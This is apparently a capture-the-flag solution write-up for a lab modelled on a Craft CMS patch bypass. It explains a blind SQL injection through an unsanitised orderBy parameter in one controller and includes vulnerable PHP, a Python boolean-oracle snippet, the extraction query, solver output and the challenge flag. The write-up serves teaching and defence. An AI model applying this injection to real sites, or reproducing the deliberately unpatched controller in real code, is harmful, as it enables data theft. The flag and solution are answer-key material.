# Forms Desk — solution

```
rectf26{th3_f1x_th4t_m1ss3d_0n3_c0ntr0ll3r}
```

Modelled on **CVE-2026-31858** (Craft CMS 5.0.0-RC1 – 5.9.8), where the
`unset()` protection added for CVE-2026-25495 was applied to
`ElementIndexesController` and never to `ElementSearchController` — so the same
`criteria[orderBy]` injection still worked, one controller over.

## 1. Notice the asymmetry

The two consoles differ by one line:

```php
function element_indexes(): void {
    $c = criteria();
    unset($c['orderBy'], $c['where'], $c['select'], $c['limit']);   // patched
    render($c, 'index');
}

function element_search(): void {
    $c = criteria();                                                // not patched
    render($c, 'search');
}
```

and `render()` splices what is left into the query:

```php
$sql = 'SELECT id, title, status FROM entries';
if (is_string($where))  $sql .= ' WHERE ' . $where;
$sql .= ' ORDER BY ' . $orderBy;
```

`ORDER BY` accepts arbitrary SQL expressions on SQLite, which is the whole
point: criteria strings were *documented* as raw, and the fix was meant to stop
them being raw on request.

## 2. Turn ORDER BY into a boolean oracle

`ORDER BY (CASE WHEN <predicate> THEN id ELSE -id END)` returns rows in
ascending order when the predicate holds and in descending order when it does
not. The first row's id is therefore one bit:

```python
def order_asc(predicate):
    expr = f"(CASE WHEN ({predicate}) THEN id ELSE -id END)"
    return first_id(expr) == 1
```

Double-check the patched console really does ignore `orderBy` — it does, and
that is what makes this a patch bypass rather than a new bug:

```
[*] index controller first id = 1 (orderBy stripped, as the fix intended)
[*] orderBy oracle confirmed on /?r=search
```

## 3. Extract the flag

Binary search per character over `unicode(substr(value,pos,1))`:

```sql
SELECT value FROM secrets WHERE name='flag'
```

```
$ python3 solution/solve.py
[*] logged in as desk
[*] recovered 48 bytes: ...0ll3r}
rectf26{th3_f1x_th4t_m1ss3d_0n3_c0ntr0ll3r}
```

About 400 requests, a few seconds.

## 4. Why the fix was incomplete

A deny-list of keys, applied per controller, is a fix that has to be remembered
in every new query surface. The upstream patch for the ship-blocking issue
eventually moved the sanitisation into the shared query layer, so every
controller inherits it; that is also the lesson of CVE-2026-25495 → CVE-2026-31858.

## 5. Reproducing

```bash
docker compose up -d --build
python3 solution/solve.py --url http://127.0.0.1:8083
```

## References

* CVE-2026-31858 — Craft CMS `ElementSearchController` blind SQL injection, the
  fix-bypass of CVE-2026-25495 (CWE-89):
  <https://nvd.nist.gov/vuln/detail/CVE-2026-31858>
  and <https://github.com/craftcms/cms/security/advisories/GHSA-g7j6-fmwx-7vp8>
* The upstream commit that closed it:
  <https://github.com/craftcms/cms/commit/e1a3dd669ae31491b86ad996e88a1d30d33d9a42>
* OWASP, *SQL injection* and *blind SQL injection*:
  <https://owasp.org/www-community/attacks/Blind_SQL_Injection>
* SQLite, `ORDER BY`, `CASE` expressions and `unicode()`/`substr()`:
  <https://www.sqlite.org/lang_expr.html>
* CWE-89, *Improper Neutralization of Special Elements used in an SQL Command*:
  <https://cwe.mitre.org/data/definitions/89.html>
